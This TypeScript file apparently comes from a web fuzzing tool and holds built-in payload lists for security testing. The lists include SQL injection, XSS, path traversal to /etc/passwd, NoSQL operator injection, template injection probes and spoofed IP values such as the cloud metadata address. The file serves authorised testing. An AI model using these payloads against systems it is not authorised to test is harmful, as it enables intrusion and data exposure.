/** Small built-in payload lists. Load your own (SecLists etc.) from a file for real work. */
export const BUILTIN_LISTS: Record<string, string[]> = {
  'Integer edges': ['0', '-1', '1', '2', '99', '100', '1000', '2147483647', '2147483648', '-2147483648', '9223372036854775807', '1e9', '0x10', '1.5', 'NaN', 'null'],
  'Type confusion (JSON)': ['null', 'true', 'false', '0', '""', '[]', '{}', '"1"', '[1]', '{"$ne":null}', '{"$gt":""}'],
  'Special characters': ["'", '"', '`', '\\', '/', ';', '|', '&', '%00', '%0d%0a', '<', '>', '{{7*7}}', '${7*7}', '../', '*', '%', '#'],
  'SQLi probes': ["'", "''", "' OR '1'='1", "' OR 1=1--", '" OR "1"="1', "1' AND SLEEP(5)--", "1;SELECT pg_sleep(5)--", "') OR ('1'='1", '1 ORDER BY 100--'],
  'XSS probes': ['<script>alert(1)</script>', '"><img src=x onerror=alert(1)>', "'><svg onload=alert(1)>", 'javascript:alert(1)', '<iframe src=javascript:alert(1)>'],
  'Path traversal': ['../../../../etc/passwd', '..%2f..%2f..%2fetc%2fpasswd', '....//....//etc/passwd', '..\\..\\..\\windows\\win.ini', '/etc/passwd%00', '%2e%2e%2f%2e%2e%2fetc%2fpasswd'],
  'HTTP methods': ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'HEAD', 'OPTIONS', 'TRACE', 'CONNECT'],
  'Roles / privilege': ['admin', 'administrator', 'root', 'superuser', 'staff', 'owner', 'user', 'guest', 'internal', 'system'],
  'IP spoof headers values': ['127.0.0.1', 'localhost', '0.0.0.0', '10.0.0.1', '192.168.0.1', '::1', '169.254.169.254'],
};

export function numberRange(from: number, to: number, step: number, pad: number): string[] {
  if (!step || (to - from) / step < 0) return [];
  const out: string[] = [];
  const n = Math.min(Math.floor((to - from) / step) + 1, 1_000_000);
  for (let i = 0; i < n; i++) {
    const v = String(from + i * step);
    out.push(pad > 0 ? v.padStart(pad, '0') : v);
  }
  return out;
}
